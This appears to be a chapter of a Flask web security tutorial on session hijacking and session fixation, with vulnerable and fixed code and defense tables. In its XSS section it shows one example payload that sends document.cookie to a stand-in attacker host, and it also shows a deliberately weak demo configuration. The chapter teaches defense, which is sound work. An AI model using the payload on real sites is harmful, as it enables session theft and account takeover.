# Session Attacks

The [Cookies](07_cookies.md) and [Sessions](08_sessions.md) chapters explained how a session cookie lets a server remember a logged-in user. [Flask-Login](11_flask_login.md) showed how that works in practice. This chapter looks at what happens when an attacker targets the session itself.

## Background

Flask uses **client-side sessions** by default — the session data is stored inside a signed cookie. Applications can also use **server-side sessions** (e.g. with Flask-Session), where the cookie holds only a session ID and the data lives on the server. Both approaches are covered in [Sessions](08_sessions.md).

Regardless of the approach, the session cookie is a **bearer token** — whoever holds it is treated as the logged-in user, no additional proof required. This makes the cookie a valuable target. Two attacks focus on the session cookie:

- **Session hijacking** — the attacker steals a valid session cookie after the user logs in.
- **Session fixation** — the attacker plants a known session ID before the user logs in.

## Session Hijacking

Session hijacking occurs when an attacker obtains a copy of a valid session cookie and uses it to impersonate the authenticated user. Because the cookie is a bearer token, stealing it is enough to gain full access.

### How It Works

An attacker can steal a session cookie in several ways:

**Network interception.** If the cookie is transmitted over unencrypted HTTP, an attacker on the same network (e.g. a public Wi-Fi hotspot) can read it from the traffic. This is sometimes called **sidejacking**.

**XSS-based theft.** If the application is vulnerable to [cross-site scripting](15_xss.md) and the session cookie is not marked `HttpOnly`, an injected script can read `document.cookie` and send it to an attacker-controlled server:

```javascript
fetch('https://evil.com/steal?c=' + document.cookie);
```

**Weak secret key.** Flask signs its session cookies with `SECRET_KEY`. If the key is weak, short, or leaked, an attacker can forge valid session cookies containing any data they choose — no theft needed. See [Flask Configuration](05_flask_configuration.md) for how to generate and protect the secret key.

### Flask Example — The Vulnerability

Here is a Flask route that sets a session cookie over HTTP without protection:

```python
from flask import Flask, session, redirect, url_for

app = Flask(__name__)
app.secret_key = "demo-secret-key"  # Use a strong random key in production

@app.route('/login', methods=['POST'])
def login():
    # ... verify credentials ...
    session['user_id'] = user.id
    return redirect(url_for('dashboard'))
```

Flask sets `HttpOnly` on the session cookie by default, which blocks JavaScript access. However, it does not set `Secure`, so the cookie is still sent over unencrypted HTTP — making it visible to anyone watching the network.

### Defenses

| Defense | How it helps |
| --- | --- |
| **HTTPS everywhere** | Encrypts cookies in transit, preventing network sniffing. |
| **`Secure` cookie flag** | Ensures the cookie is only sent over HTTPS. |
| **`HttpOnly` cookie flag** | Prevents JavaScript from reading the cookie, blocking XSS-based theft. |
| **`SameSite` cookie flag** | Restricts cross-site cookie sending, primarily a [CSRF](18_csrf.md) defense but also reduces session exposure. |
| **Session timeouts** | Limits how long a stolen cookie remains valid. |
| **Strong secret key** | Prevents attackers from forging signed session cookies. |

### Flask Example — The Fix

```python
app.config.update(
    SESSION_COOKIE_SECURE=True,       # only send the cookie over HTTPS
    SESSION_COOKIE_HTTPONLY=True,      # block JavaScript access (already the default)
    SESSION_COOKIE_SAMESITE='Lax',    # restrict cross-site cookie sending
    PERMANENT_SESSION_LIFETIME=1800,  # 30 minutes
)
```

`SESSION_COOKIE_HTTPONLY` is already `True` by default in Flask — it is included here for completeness. The key changes are `Secure` (requires HTTPS) and `SameSite='Lax'`.

`PERMANENT_SESSION_LIFETIME` controls how long a session cookie stays valid — 1800 seconds (30 minutes) in this example. After that time, Flask rejects the cookie even if the browser still has it. For this setting to take effect, the login view must set `session.permanent = True`; otherwise Flask treats the cookie as a browser session that expires when the user closes the browser.

## Session Fixation

Session hijacking steals a cookie after login. Session fixation takes the opposite approach — the attacker **sets** the session ID *before* the victim logs in. If the server keeps the same session ID after authentication, the attacker already knows it and can use it to impersonate the user.

<img src="../pics/session-attacks.png" alt="segment" width="600">

### How It Works

1. The attacker obtains a valid session ID from the target site (e.g. by visiting it).
2. The attacker tricks the victim into using that session ID — for example, by sending a link with the session ID embedded, or through XSS on a subdomain.
3. The victim logs in. The server authenticates the session but does not issue a new session ID.
4. The attacker uses the pre-known session ID to access the victim's authenticated session.

The core defense is straightforward: **regenerate the session ID after login**. Once the server issues a new ID, the attacker's pre-planted ID becomes worthless.

### Flask's Default Sessions and Fixation

Whether session fixation is a risk depends on the type of session the application uses.

With **server-side sessions** (e.g. Flask-Session), the cookie holds a session ID that references data on the server. If the application does not replace that ID after login, the attacker's pre-planted ID now points to an authenticated session — that is classic session fixation.

With **Flask's default client-side sessions**, the situation is different. The cookie holds the actual session data, signed with the server's secret key. There is no separate session ID on the server. When the application writes `session['user_id'] = user.id`, Flask generates a new signed cookie containing the updated data. The old cookie — which does not contain `user_id` — cannot grant access to the authenticated session.

This means Flask's default sessions are **not susceptible to traditional session fixation**. However, calling `session.clear()` before writing authentication data is still good practice — it removes any data accumulated during the anonymous session so it does not carry over into the authenticated session:

```python
@app.route('/login', methods=['POST'])
def login():
    username = request.form['username']
    password = request.form['password']

    user = User.query.filter_by(username=username).first()
    if user and bcrypt.check_password_hash(user.password_hash, password):
        session.clear()               # discard any pre-login session data
        session['user_id'] = user.id  # Flask issues a new signed cookie
        return redirect(url_for('dashboard'))

    return 'Invalid credentials', 401
```

> **Note:** `session.clear()` creates a new empty cookie for the current response — it does not revoke previously issued signed cookies. If an attacker has already obtained a copy of an authenticated cookie, that copy remains valid until it expires. This is a fundamental limitation of client-side sessions. Server-side sessions (such as those provided by Flask-Session) support immediate revocation by deleting the session record from the server.

### Additional Defenses

| Defense | How it helps |
| --- | --- |
| **Regenerate after any privilege change** | Clear and rebuild the session whenever the user's privileges change — login, password change, or role change. |
| **Reject session IDs from URL parameters** | Only accept session IDs from cookies, never from query strings. Flask does this by default. |
| **`__Host-` cookie prefix** | Naming the session cookie with the `__Host-` prefix (e.g. `__Host-session`) tells the browser to enforce strict rules: the cookie must be `Secure`, must have `Path=/`, and must not include a `Domain` attribute. This prevents an attacker on a subdomain from injecting a cookie that the main site would accept. |

---

[← Previous: SQL Injection](16_sql_injection.md) | [Next: Cross-Site Request Forgery →](18_csrf.md)
